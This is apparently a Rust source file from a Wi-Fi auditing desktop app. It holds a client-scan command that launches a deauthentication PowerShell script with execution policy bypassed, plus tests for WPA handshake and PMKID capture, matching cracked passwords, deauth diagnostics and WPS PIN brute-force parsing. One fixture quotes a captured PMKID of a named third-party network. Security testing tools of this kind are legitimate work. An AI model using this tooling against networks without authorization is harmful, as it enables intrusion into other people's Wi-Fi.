// ── E0-32b: escaneo read-only de clientes AIC8800D80 (sin TX) ────────────────

#[derive(Serialize)]
pub struct AicClient {
    pub mac: String,
    pub frames: u32,
}

#[derive(Serialize)]
pub struct AicScanClientsResult {
    pub success: bool,
    pub message: String,
    pub clients: Vec<AicClient>,
    pub restored_vendor: bool,
    pub output: String,
}

fn parse_aic_clients(out: &str) -> Vec<AicClient> {
    let mut agg: std::collections::HashMap<String, u32> = std::collections::HashMap::new();
    for line in out.lines() {
        let t = line.trim();
        // "  client 42:81:41:55:4f:69 frames=10"
        if let Some(rest) = t.strip_prefix("client ") {
            let mut it = rest.split_whitespace();
            if let (Some(mac), Some(fr)) = (it.next(), it.next()) {
                if is_mac(mac) {
                    let frames = fr.strip_prefix("frames=").and_then(|x| x.parse::<u32>().ok()).unwrap_or(0);
                    // B8 revisión 2026-12-07: dedupe REAL por MAC (el antiguo
                    // sort+dedup_by solo quitaba duplicados contiguos). `max`
                    // evita inflar si el cliente aparece en dos pasadas.
                    let e = agg.entry(mac.to_lowercase()).or_insert(frames);
                    if frames > *e { *e = frames; }
                }
            }
        }
    }
    let mut v: Vec<AicClient> = agg.into_iter()
        .map(|(mac, frames)| AicClient { mac, frames })
        .collect();
    v.sort_by(|a, b| b.frames.cmp(&a.frames).then(a.mac.cmp(&b.mac)));
    v
}

/// Escaneo read-only de clientes de un AP con el AIC8800D80 (sin TX). Rebind
/// WinUSB reversible + restaura vendor. No simula; `clients` vacío = no visto.
/// Sin hardcode. NO `FIRMWARE(8)`.
#[command]
pub async fn aic_scan_clients(bssid: String, freq: u16, scan_secs: Option<u32>, observe_secs: Option<u32>) -> AicScanClientsResult {
    let fail = |msg: String| AicScanClientsResult { success: false, message: msg, clients: vec![], restored_vendor: false, output: String::new() };
    let bssid = bssid.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    let scan_secs = scan_secs.unwrap_or(8).clamp(1, 60);
    let observe_secs = observe_secs.unwrap_or(2).clamp(1, 30);

    let root = match usb_tx_root() { Some(d) => d, None => return fail("❌ Binarios usb_tx no encontrados (aic_fw.exe).".into()) };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = match [
        root.join("aic_deauth.ps1"),
        root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1"),
    ].into_iter().find(|p| p.exists()) { Some(p) => p.to_string_lossy().into_owned(), None => return fail("❌ aic_deauth.ps1 no encontrado".into()) };
    let usb_inf = {
        let cands = [root.join("aic_winusb_pkg").join("aic8800_winusb.inf"), root.join("aic8800_winusb.inf")];
        cands.iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default()
    };

    let log = "C:\\Users\\Public\\aic_scan_app.log";
    let result_file = "C:\\Users\\Public\\aic_scan_app.result";

    let q = |s: &str| s.replace('\'', "''");
    let inner = format!(
        "& '{}' -Mode scan -Bssid '{}' -Freq {} -FloodSecs {} -TailSecs {} -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        q(&script), q(&bssid), freq, scan_secs, observe_secs, q(&exe), q(&usb_inf), q(log), q(result_file),
    );

    // Un solo rebind WinUSB a la vez (B4 revisión 2026-12-07).
    // Borrado de result DENTRO del lock (sin ventana de carrera entre sesiones).
    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe").args(["-NoProfile","-ExecutionPolicy","Bypass","-Command",&inner]).output()
    }).await;
    match spawn { Ok(Ok(_)) => {}, Ok(Err(e)) => return fail(format!("❌ elevación UAC: {e}")), Err(_) => return fail("join error".into()) }
    let result_code = read_result_text(result_file).and_then(|s| s.strip_prefix("result=").map(|v| v.to_string())).and_then(|v| v.parse::<i32>().ok());
    let output = std::fs::read_to_string(format!("{result_file}.out")).unwrap_or_default();
    let log_text = std::fs::read_to_string(log).unwrap_or_default();
    let combined = if output.is_empty() { log_text.clone() } else { output.clone() };
    let mut restored_vendor = result_code == Some(0) || (result_code != Some(2) && log_text.contains("Vendor restored:"));
    let result_code = match result_code { Some(c) => c, None => return fail(format!("❌ sin resultado (¿UAC cancelado?). {combined}")) };
    // 1.0.109: result=2 → un reintento de restore (misma causa raíz que en
    // aic_mon_capture: la antena quedaba atrapada en WinUSB).
    let mut recovered = false;
    if !restored_vendor && result_code == 2 && retry_vendor_restore_once().await {
        restored_vendor = true;
        recovered = true;
    }
    let clients = parse_aic_clients(&combined);
    let mut message = if !clients.is_empty() {
        format!("✅ {} cliente(s) visto(s); el más activo `{}`.", clients.len(), clients[0].mac)
    } else { "⚠️ Ningún cliente visto (¿tráfico/ventana/2,4 vs 5 GHz?). No se transmitió.".into() };
    if result_code == 2 && recovered {
        message = format!("⚠️ El vendor no se restauró a la primera (result=2) pero sí en el reintento automático. {message}");
    } else if result_code == 2 {
        message = format!("⚠️ CRITICAL: el driver vendor NO se restauró (result=2); la antena sigue en WinUSB. Usa «Restaurar antena». {message}");
    }

    AicScanClientsResult { success: restored_vendor && (result_code == 0 || recovered), message, clients, restored_vendor, output: combined }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn archive_material_copies_by_bssid_and_skips_empty() {
        // 1.0.108: el material queda por BSSID aunque la ruta principal se
        // pise después con la captura de otro AP.
        let dir = std::env::temp_dir().join(format!("uifipill_archive_test_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let hash = dir.join("aic_handshake.pcap.22000");
        let pcap = dir.join("aic_handshake.pcap");
        std::fs::write(&hash, "WPA*02*mic*aa*bb*ssid*nonce*frame*00\n").unwrap();
        std::fs::write(&pcap, vec![0u8; 100]).unwrap();
        let ap = archive_material(&dir, "48:22:54:88:29:D6", pcap.to_str().unwrap(), hash.to_str().unwrap())
            .expect("con material debe archivar");
        assert!(ap.ends_with("archive\\48-22-54-88-29-d6.22000") || ap.ends_with("archive/48-22-54-88-29-d6.22000"), "ruta: {ap}");
        assert!(std::path::Path::new(&ap).exists());
        assert!(dir.join("archive").join("48-22-54-88-29-d6.pcap").exists());
        // sin líneas WPA no se archiva nada
        std::fs::write(&hash, "").unwrap();
        assert!(archive_material(&dir, "48:22:54:88:29:D6", pcap.to_str().unwrap(), hash.to_str().unwrap()).is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn wps_entry_from_beacon_parses_subtypes_1_and_4() {
        // Beacon con SSID+DS+IE WPS (subtipo 1 y 4), AP locked, versión 2.0,
        // y E0-43: ConfigMethods/DevicePasswordID/State/SelectedRegistrar.
        let mk = |subtype: u8, with_new_attrs: bool| -> Vec<u8> {
            let mut f = vec![0x80, 0x00];
            f.extend_from_slice(&[0u8; 2]);
            f.extend_from_slice(&[0xFF; 6]);
            f.extend_from_slice(&[0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]);
            f.extend_from_slice(&[0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF]);
            f.extend_from_slice(&[0u8; 10]);
            f.extend_from_slice(&[0x64, 0x00]);
            f.extend_from_slice(&[0x31, 0x04]);
            f.push(0); f.push(5); f.extend_from_slice(b"WIFI2");
            f.push(3); f.push(1); f.push(6);
            let mut wps = vec![0x00, 0x50, 0xF2, subtype];
            wps.extend_from_slice(&[0x10, 0x4A, 0x00, 0x01, 0x20]); // Version 2.0
            wps.extend_from_slice(&[0x10, 0x57, 0x00, 0x01, 0x01]); // AP Setup Locked
            if with_new_attrs {
                wps.extend_from_slice(&[0x10, 0x08, 0x00, 0x02, 0x01, 0x80]); // Keypad|PushButton
                wps.extend_from_slice(&[0x10, 0x12, 0x00, 0x02, 0x00, 0x02]); // Machine-generated PIN
                wps.extend_from_slice(&[0x10, 0x41, 0x00, 0x01, 0x01]); // SelectedRegistrar
                wps.extend_from_slice(&[0x10, 0x44, 0x00, 0x01, 0x01]); // WPS State not configured
            }
            f.push(221); f.push(wps.len() as u8); f.extend_from_slice(&wps);
            f
        };
        for subtype in [1u8, 4u8] {
            let e = wps_entry_from_beacon(&mk(subtype, true)).expect("con IE WPS");
            assert_eq!(e.bssid, "AA:BB:CC:DD:EE:FF");
            assert_eq!(e.essid, "WIFI2");
            assert_eq!(e.channel, Some(6));
            assert_eq!(e.wps_version, "2.0");
            assert!(e.wps_locked);
            assert_eq!(e.wps_config_methods, Some(0x0180), "Keypad|PushButton");
            assert_eq!(e.wps_password_id, Some(0x0002), "Machine-generated");
            assert_eq!(e.wps_state, Some(0x01), "not configured");
            assert!(e.wps_selected_registrar);
        }
        // Sin los atributos nuevos: None/false, no se inventa nada.
        let e = wps_entry_from_beacon(&mk(1, false)).expect("IE WPS con version+locked");
        assert_eq!(e.wps_version, "2.0");
        assert!(e.wps_locked);
        assert_eq!(e.wps_config_methods, None);
        assert_eq!(e.wps_password_id, None);
        assert_eq!(e.wps_state, None);
        assert!(!e.wps_selected_registrar);
        let mut plain = mk(1, false);
        plain.truncate(36 + 7 + 3);
        assert!(wps_entry_from_beacon(&plain).is_none());
    }

    #[test]
    fn count_wpa_lines_only_counts_crackeable_material() {
        assert_eq!(count_wpa_lines("WPA*01*pmkid*aa*bb*ssid\n"), 1);
        assert_eq!(count_wpa_lines("WPA*02*mic*aa*bb*ssid*nonce*frame*00\n"), 1);
        // Ni líneas vacías ni basura cuentan.
        assert_eq!(count_wpa_lines("\n  \n#comentario\nWPA*01*x*a*b*s"), 1);
        assert_eq!(count_wpa_lines("basura\nEscrito: fichero\nWPA*03*no"), 0);
        assert_eq!(count_wpa_lines(""), 0);
    }

    #[test]
    fn failed_capture_restores_previous_22000() {
        let dir = std::env::temp_dir().join(format!("uifipill_keep22000_{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let f = dir.join("x.22000");
        let good = "WPA*02*mic*aa*bb*ssid*nonce*frame*00\n";
        // Una captura previa válida…
        std::fs::write(&f, good).unwrap();
        let prev = read_prev_22000(f.to_string_lossy().as_ref());
        assert!(prev.is_some());
        // …la captura nueva deja el fichero vacío…
        std::fs::write(&f, "").unwrap();
        assert!(restore_prev_22000(f.to_string_lossy().as_ref(), &prev).contains("conserva"));
        // …y se restaura lo que había.
        assert_eq!(std::fs::read_to_string(&f).unwrap(), good);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn aic_cache_reads_meta_and_hash_before_cleanup() {
        let dir = std::env::temp_dir().join(format!("uifipill_aic_cache_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let meta = dir.join("capture.meta");
        let pcap = dir.join("capture.pcap");
        let hash = dir.join("capture.pcap.22000");
        let target = "bssid=00:11:22:33:44:55\nfreq=5180\n";
        // 1.0.118: el material debe ser DEL objetivo (MAC_AP en el campo 3 y
        // ESSID hex en el 5); antes las fixtures no lo reflejaban.
        let good = "WPA*02*mic*001122334455*aabbccddeeff*746573746e6574*nonce*frame*00\n";
        std::fs::write(&meta, target).unwrap();
        std::fs::write(&pcap, [0u8; 25]).unwrap();
        std::fs::write(&hash, good).unwrap();
        fn as_str(p: &std::path::Path) -> &str { p.to_str().unwrap() }
        let (reuse, prev) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), target,
            "00:11:22:33:44:55", "", "testnet");
        assert!(reuse);
        assert_eq!(prev.as_deref(), Some(good));
        let (reuse_other, prev_other) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), "bssid=other\nfreq=5180\n",
            "00:11:22:33:44:55", "", "testnet");
        assert!(!reuse_other);
        assert!(prev_other.is_none());
        std::fs::remove_file(&pcap).unwrap();
        let (reuse_missing, prev_same) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), target,
            "00:11:22:33:44:55", "", "testnet");
        assert!(!reuse_missing);
        assert_eq!(prev_same.as_deref(), Some(good));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn aic_cache_rejects_material_from_other_network() {
        // Reproduce el fallo medido 2026-12-12: meta del objetivo actual (el
        // que se va a atacar) pero el .22000 compartido contiene el PMKID de
        // OTRA red restaurado por una captura vacía. No debe reutilizarse.
        let dir = std::env::temp_dir().join(format!("uifipill_aic_cache_foreign_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let meta = dir.join("capture.meta");
        let pcap = dir.join("capture.pcap");
        let hash = dir.join("capture.pcap.22000");
        let target = "bssid=00:11:22:33:44:55\nfreq=2437\n";
        // PMKID real de sagemcomDEF0 (44:d4:54:bc:de:f6) del log 12:20.
        let foreign = "WPA*01*496962ddb7403d8dcf1c4140bf72b64a*44d454bcdef6*ecc1ab4e0009*736167656d636f6d44454630***\n";
        std::fs::write(&meta, target).unwrap();
        std::fs::write(&pcap, [0u8; 25]).unwrap();
        std::fs::write(&hash, foreign).unwrap();
        fn as_str(p: &std::path::Path) -> &str { p.to_str().unwrap() }
        let (reuse, prev) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), target,
            "00:11:22:33:44:55", "", "MIWIFI_APUM");
        assert!(!reuse, "material de otra red no debe reutilizarse");
        assert!(prev.is_none(), "no debe restaurarse material ajeno");
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn material_matches_target_accepts_twin_band_by_essid() {
        let ap = "WPA*01*496962ddb7403d8dcf1c4140bf72b64a*44d454bcdef6*ecc1ab4e0009*736167656d636f6d44454630***";
        // Mismo AP.
        assert!(material_matches_target(ap, "44:d4:54:bc:de:f6", "", "sagemcomDEF0"));
        // Mismo AP con MAC sin separadores (formato real del .22000) y vacío.
        assert!(material_matches_target(ap, "44d454bcdef6", "", ""));
        assert!(material_matches_target(ap, "44:D4:54:BC:DE:F6", "", ""));
        // Banda gemela del mismo SSID (BSSID distinto) por ESSID.
        assert!(material_matches_target(ap, "44:d4:54:bc:de:f0", "", "sagemcomDEF0"));
        // Otra red con otro BSSID y otro ESSID: NO.
        assert!(!material_matches_target(ap, "58:b6:33:31:98:78", "", "MIWIFI_APUM"));
        // La banda alternativa explícita también cuenta aunque el ESSID no case.
        assert!(material_matches_target(ap, "00:11:22:33:44:55", "44:d4:54:bc:de:f6", "otra"));
        // Sin material WPA: nunca.
        assert!(!material_matches_target("Escrito: x\n", "44:d4:54:bc:de:f6", "", "sagemcomDEF0"));
    }

    #[test]
    fn result_text_strips_utf8_bom() {
        let dir = std::env::temp_dir().join(format!("uifipill_bom_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("r.result");
        // Bytes reales medidos (2026-12-09): BOM UTF-8 + "result=0\r\n".
        std::fs::write(&f, [0xEF, 0xBB, 0xBF, b'r', b'e', b's', b'u', b'l', b't', b'=', b'0', b'\r', b'\n']).unwrap();
        assert_eq!(read_result_text(f.to_str().unwrap()).as_deref(), Some("result=0"));
        std::fs::write(&f, "  result=2 \n").unwrap();
        assert_eq!(read_result_text(f.to_str().unwrap()).as_deref(), Some("result=2"));
        assert_eq!(read_result_text("C:\\no\\existe\\x.result"), None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn aic_cache_does_not_reuse_failed_capture() {
        let dir = std::env::temp_dir().join(format!("uifipill_aic_cache_empty_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let meta = dir.join("capture.meta");
        let pcap = dir.join("capture.pcap");
        let hash = dir.join("capture.pcap.22000");
        let target = "bssid=00:11:22:33:44:55\nfreq=5180\n";
        std::fs::write(&meta, target).unwrap();
        std::fs::write(&pcap, [0u8; 25]).unwrap();
        fn as_str(p: &std::path::Path) -> &str { p.to_str().unwrap() }
        // Captura fresca pero SIN material: NO se reutiliza (antes sí, y el
        // cazador "intentaba" N veces reprocesando el mismo pcap fallido).
        std::fs::write(&hash, "Escrito: x\n").unwrap();
        let (reuse_empty, prev_empty) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), target,
            "00:11:22:33:44:55", "", "testnet");
        assert!(!reuse_empty);
        assert!(prev_empty.is_none());
        // Con material válido del objetivo sí se reutiliza.
        std::fs::write(&hash, "WPA*02*mic*001122334455*aabbccddeeff*746573746e6574*nonce*frame*00\n").unwrap();
        let (reuse_ok, prev_ok) = aic_cache_state(
            as_str(&meta), as_str(&pcap), as_str(&hash), target,
            "00:11:22:33:44:55", "", "testnet");
        assert!(reuse_ok);
        assert!(prev_ok.is_some());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn cracked_line_must_match_current_hash() {
        // Falso éxito medido 2026-12-10: un `.cracked` de La Fory en la ruta
        // compartida se daba por bueno en un intento contra WIFI2.
        let dir = std::env::temp_dir().join(format!("uifipill_crackedmatch_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let hash = dir.join("x.22000");
        std::fs::write(&hash, "WPA*02*aaa*bb*ssid*nonce*frame*00\n").unwrap();
        let h = hash.to_str().unwrap();
        assert!(cracked_line_matches(h, "WPA*02*aaa*bb*ssid*nonce*frame*00:secreta"));
        assert!(!cracked_line_matches(h, "WPA*02*otra*bb*ssid*nonce*frame*00:vieja"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    // F18 cont.88: `.cracked` matching + `.22000` previo restaurado + `total==0`
    // NO puede salir como `pcap sin hash`; es handshake ya crackeado.
    #[test]
    fn total_zero_restored_previous_with_matching_cracked_is_already_cracked() {
        let dir = std::env::temp_dir().join(format!("uifipill_f18_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let pcap = dir.join("x.pcap").to_string_lossy().into_owned();
        let hash = dir.join("x.pcap.22000").to_string_lossy().into_owned();
        let alt_pcap = dir.join("x_alt.pcap").to_string_lossy().into_owned();
        let alt_hash = dir.join("x_alt.pcap.22000").to_string_lossy().into_owned();
        let good = "WPA*01*pmkid*aa*bb*ssid";
        let good_full = good.to_string() + "\n";
        let cracked_path = format!("{hash}.cracked");
        std::fs::write(&cracked_path, format!("WPA*02*otra*bb*ssid*nonce*frame*00:vieja\n{good}:secreta\n")).unwrap();
        let _ = std::fs::remove_file(&hash);
        let r = tauri::async_runtime::block_on(finish(
            &pcap, &hash, "ssid", String::new(), alt_pcap, alt_hash, Some(good_full.clone()),
        ));
        assert!(r.success, "{}", r.message);
        assert!(r.cracked.starts_with(&format!("{good}:")), "cracked={}", r.cracked);
        assert!(r.hash_count >= 1);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn matching_cracked_line_is_found_after_stale_lines() {
        let dir = std::env::temp_dir().join(format!("uifipill_cracked_multi_usb_{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let hash = dir.join("x.22000");
        let cracked = dir.join("x.22000.cracked");
        let valid_hash = "WPA*02*aaa*bb*ssid*nonce*frame*00";
        std::fs::write(&hash, format!("{valid_hash}\n")).unwrap();
        std::fs::write(&cracked, "WPA*02*otra*bb*ssid*nonce*frame*00:vieja\n\nWPA*01*no*x\nWPA*02*aaa*bb*ssid*nonce*frame*00:secreta\n").unwrap();
        let h = hash.to_str().unwrap();
        let got = find_matching_cracked_line(h, cracked.to_str().unwrap()).expect("matching second line");
        assert!(got.starts_with(&format!("{valid_hash}:")));
        assert!(got.ends_with("secreta"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn result_code_falls_back_to_log_end_line() {
        // Sin .result legible, el `=== END result=N ===` del log del script
        // evita el engañoso result=None (medido 2026-12-10).
        assert_eq!(result_code_from_log("...running...\n=== END result=0 ===\n"), Some(0));
        assert_eq!(result_code_from_log("=== END result=2 ===\n"), Some(2));
        assert_eq!(result_code_from_log("sin cierre todavia\n"), None);
        assert_eq!(result_code_from_log(""), None);
    }

    #[test]
    fn diagnostics_explain_missing_material() {
        let log = "AIC_DEAUTH_CLIENT data_frames=29 ap_frames=176 candidates=0\n\
                   AIC_DEAUTH_CLIENT clientless_result assoc=0 eapol=0 m1=0\n";
        let d = aic_capture_diagnostics(log);
        assert!(d.contains("candidates=0"));
        assert!(d.contains("asociación falsa"));
        assert!(!aic_capture_diagnostics("AIC_DEAUTH_CLIENT candidates=2\n").contains("candidates=0"));
        assert!(aic_capture_diagnostics("AIC_DEAUTH_CLIENT using forced client aa:bb:cc:dd:ee:ff\n").contains("cliente forzado"));
        // Deauth enviado sin efecto (log real 2026-12-10, cont. 78).
        let dead = "AIC_DEAUTH_CLIENT_RESULT client=50:31:23:27:f8:dd mode=fixed tx=0 sent=16 cycles=3 frames_after=157 data_after=133 reassoc=0 probes=1 eapol=4 m1=0 m2=3 m3=1 m1_client=0 m2_client=0 pair_client=0 flood=135\n";
        let d2 = aic_capture_diagnostics(dead);
        assert!(d2.contains("sin efecto observado"), "diag={d2}");
        assert!(d2.contains("cliente=50:31:23:27:f8:dd"), "diag={d2}");
        assert!(d2.contains("flood=135"), "diag={d2}");
        assert!(aic_capture_diagnostics("otra cosa").is_empty());
    }

    #[test]
    fn diagnostics_surface_mfpr_client_candidates_flood() {
        // 1.0.105: con este log el mensaje debe decir PMF confirmado y el
        // detalle del intento, no solo hipótesis genéricas.
        let log = "AIC_DEAUTH_CLIENT data_frames=200 ap_frames=300 candidates=6\n\
                   AIC_DEAUTH_CLIENT rsn_caps=0x004c mfpc=true mfpr=true\n\
                   AIC_DEAUTH_CLIENT_RESULT client=44:ef:26:8d:06:c6 mode=fixed tx=0 sent=8 cycles=3 frames_after=500 data_after=400 reassoc=0 probes=0 eapol=0 m1=0 m2=0 m3=0 m1_client=0 m2_client=0 pair_client=0 flood=0\n";
        let d = aic_capture_diagnostics(log);
        assert!(d.contains("sin efecto observado"), "diag={d}");
        assert!(d.contains("MFPR=1"), "diag={d}");
        assert!(d.contains("cliente=44:ef:26:8d:06:c6"), "diag={d}");
        assert!(d.contains("candidates=6"), "diag={d}");
        assert!(d.contains("flood=0"), "diag={d}");
        // Sin MFPR en el log no se afirma PMF obligatorio.
        assert!(!aic_capture_diagnostics(dead_log_no_pmf()).contains("MFPR=1"));
    }

    fn dead_log_no_pmf() -> &'static str {
        "AIC_DEAUTH_CLIENT rsn_caps=0x000c mfpc=false mfpr=false\nAIC_DEAUTH_CLIENT_RESULT client=aa:bb:cc:dd:ee:ff mode=fixed tx=0 sent=8 cycles=1 frames_after=9 data_after=9 reassoc=0 probes=0 eapol=0 m1=0 m2=0 m3=0 m1_client=0 m2_client=0 pair_client=0 flood=42\n"
    }

    #[test]
    fn parses_chan_preflight_json() {
        #[derive(serde::Deserialize)]
        #[allow(dead_code)] // error/message se validan en otros casos del parser
        struct R { ok: Option<bool>, actual: Option<u8>, error: Option<String>, message: Option<String> }
        let line = "{\"ok\":true,\"requested\":4,\"actual\":4,\"n\":242,\"r\":2,\"k\":7}";
        let p: R = serde_json::from_str(line).unwrap();
        assert_eq!(p.actual, Some(4));
        assert_eq!(p.ok, Some(true));
    }

    #[test]
    fn sniff_frames_from_final_summary() {
        let out = "✅ RX armado\n✅ Capturados 524 frames → C:\\tmp\\a.pcap\n   Convertir: pcap_to_22000";
        assert_eq!(sniff_frames(out), Some(524));
    }

    #[test]
    fn sniff_frames_zero_is_honest() {
        let out = "✅ Capturados 0 frames → C:\\tmp\\z.pcap\n⚠️ 0 frames en 300s";
        assert_eq!(sniff_frames(out), Some(0));
    }

    #[test]
    fn sniff_frames_falls_back_to_progress_when_killed() {
        // Proceso cancelado (kill): sin línea "Capturados" final.
        let out = "$ rt3070_sniff\nPROGRESS t=120s/300s frames=10342 pcap=1234567B\nPROGRESS t=130s/300s frames=11001 pcap=1310720B\n";
        assert_eq!(sniff_frames(out), Some(11001));
    }

    #[test]
    fn sniff_frames_missing_evidence() {
        assert_eq!(sniff_frames("No se pudo abrir RT3070"), None);
        assert_eq!(sniff_frames("⚠️ read_bulk: Pipe"), None);
    }

    #[test]
    fn wps_ie_synthetic_pcap() {
        let attrs = [
            0x10,0x4a,0x00,0x01,0x10,
            0x10,0x57,0x00,0x01,0x01,
            // E0-43: Label(0x0004)|Display(0x0008)|PhysicalDisplay(0x4000)
            0x10,0x08,0x00,0x02,0x40,0x0c,
            0x10,0x12,0x00,0x02,0x00,0x00, // Default PIN
            0x10,0x44,0x00,0x01,0x02,       // WPS State configured
        ];
        let mut frame = vec![0u8; 36];
        frame[0] = 0x80; // beacon subtype
        frame[10..16].copy_from_slice(&[0xd8,0xa7,0x56,0x31,0xbf,0x14]); // a2 = TA/BSSID
        frame[16..22].copy_from_slice(&[0xd8,0xa7,0x56,0x31,0xbf,0x14]);
        frame.extend_from_slice(&[0,4,b'T',b'E',b'S',b'T']);
        frame.extend_from_slice(&[3,1,6]);
        frame.push(221); frame.push((4 + attrs.len()) as u8);
        frame.extend_from_slice(&[0x00,0x50,0xf2,0x04]); frame.extend_from_slice(&attrs);

        let mut rec = Vec::new();
        rec.extend_from_slice(&1u32.to_le_bytes());
        rec.extend_from_slice(&2u32.to_le_bytes());
        rec.extend_from_slice(&(frame.len() as u32).to_le_bytes());
        rec.extend_from_slice(&(frame.len() as u32).to_le_bytes());
        rec.extend_from_slice(&frame);

        let mut pcap = Vec::new();
        pcap.extend_from_slice(&0xa1b2c3d4u32.to_le_bytes());
        pcap.extend_from_slice(&2u16.to_le_bytes()); pcap.extend_from_slice(&4u16.to_le_bytes());
        pcap.extend_from_slice(&0i32.to_le_bytes()); pcap.extend_from_slice(&0u32.to_le_bytes());
        pcap.extend_from_slice(&65535u32.to_le_bytes()); pcap.extend_from_slice(&105u32.to_le_bytes());
        pcap.extend_from_slice(&rec);

        let entries = parse_wps_from_raw_dlt105_pcap(&pcap);
        assert_eq!(entries.len(),1);
        assert_eq!(entries[0].wps_version,"1.0");
        assert!(entries[0].wps_locked);
        assert_eq!(entries[0].wps_config_methods, Some(0x400c));
        assert_eq!(entries[0].wps_password_id, Some(0x0000));
        assert_eq!(entries[0].wps_state, Some(0x02));
        assert!(!entries[0].wps_selected_registrar);
        assert_eq!(entries[0].channel,Some(6));
        assert_eq!(entries[0].essid,"TEST");
        // Y el mismo beacon cuenta como «visto» para el negativo WPS.
        assert_eq!(seen_bssids_from_raw_dlt105_pcap(&pcap), vec!["D8:A7:56:31:BF:14".to_string()]);
    }

    #[test]
    fn wps_probe_result_parses_only_real_tokens() {
        // E0-44: línea real del worker tras M3/M4.
        let ok = "AIC_WPS_PROBE_RESULT assoc=Some(0) identity=true m1=true m2=true pubr_len=192 m3=true m4=true cfg_error=Some(0) eap_fail=false data_ap=3";
        let s = parse_wps_probe_result(ok).expect("resultado");
        assert!(s.associated);
        assert_eq!(s.assoc_status, Some(0));
        assert!(s.m1 && s.m2 && s.m3 && s.m4);
        assert_eq!(s.cfg_error, Some(0));
        assert!(!s.eap_fail && !s.arg_error);

        // Asociación no completada: no se puede inferir PIN.
        let noassoc = "AIC_WPS_PROBE_RESULT assoc=None identity=false m1=true m2=false pubr_len=0 m3=false m4=false cfg_error=None eap_fail=false data_ap=0";
        let s = parse_wps_probe_result(noassoc).expect("resultado");
        assert!(!s.associated);
        assert_eq!(s.assoc_status, None);
        assert!(!s.m2 && !s.m4);
        assert_eq!(s.cfg_error, None);

        // Rechazo real del AP: status 17 se conserva y se explica sin D-04.
        let rej = "AIC_WPS_PROBE_RESULT assoc=Some(17) identity=false m1=false m2=false cfg_error=None";
        let s = parse_wps_probe_result(rej).expect("resultado");
        assert!(!s.associated);
        assert_eq!(s.assoc_status, Some(17));
        assert!(assoc_failure_text(s.assoc_status).contains("status 17"));
        assert!(assoc_failure_text(None).contains("no devolvió AssocResp"));

        // PIN rechazado en M4 con ConfigError.
        let bad = "AIC_WPS_PROBE_RESULT assoc=Some(0) identity=true m1=true m2=true pubr_len=192 m3=true m4=true cfg_error=Some(18) eap_fail=false data_ap=3";
        let s = parse_wps_probe_result(bad).expect("resultado");
        assert_eq!(s.cfg_error, Some(18));
        assert!(!(s.m4 && s.cfg_error == Some(0)));

        // Argumentos inválidos y ausencia de línea.
        let arg = "AIC_WPS_PROBE_RESULT error=arg_inv pin=123 ssid_len=0";
        assert!(parse_wps_probe_result(arg).expect("resultado").arg_error);
        assert!(parse_wps_probe_result("ruido sin resultado").is_none());
    }

    #[test]
    fn freq_to_channel_and_native_service() {
        assert_eq!(freq_to_channel(2412), 1);
        assert_eq!(freq_to_channel(2437), 6);
        assert_eq!(freq_to_channel(2472), 13);
        assert_eq!(freq_to_channel(5180), 36);
        assert_eq!(freq_to_channel(5500), 100);
        assert_eq!(freq_to_channel(5745), 149);
        assert_eq!(freq_to_channel(5825), 165);
        assert_eq!(freq_to_channel(2400), 0);
        assert!(service_is_windows_native("aicusbwifi"));
        assert!(service_is_windows_native("WinUSB"));
        assert!(!service_is_windows_native("usbip"));
        assert!(!service_is_windows_native("VBoxUSB"));
    }

    #[test]
    fn wps_binding_hint_routes_vboxusb_to_linux_engine() {
        let log = "Initial binding: VBoxUSB / oem367.inf\nERROR: Binding vendor inesperado; rechazo rebind";
        let h = wps_binding_hint(log).expect("hint");
        assert!(h.contains("VBoxUSB") && h.contains("Motor Linux") && h.contains("No lo desconectes"));
        assert!(wps_binding_hint("Initial binding: aicusbwifi / oem410.inf").is_none());
    }

    #[test]
    fn wps_probe_result_parses_confirmed_pin() {
        let line = "AIC_WPS_PROBE_RESULT assoc=Some(0) m1=true m2=true m3=true m4=true m5=true m6=true m7=true m8=false cred=false loop=pin_confirmed attempts=6 pin=******** pin_ok=12345670";
        let s = parse_wps_probe_result(line).expect("resultado");
        assert_eq!(s.loop_kind, "pin_confirmed");
        assert_eq!(s.pin_ok.as_deref(), Some("12345670"));
        assert!(s.m4 && s.m6 && !s.cred);

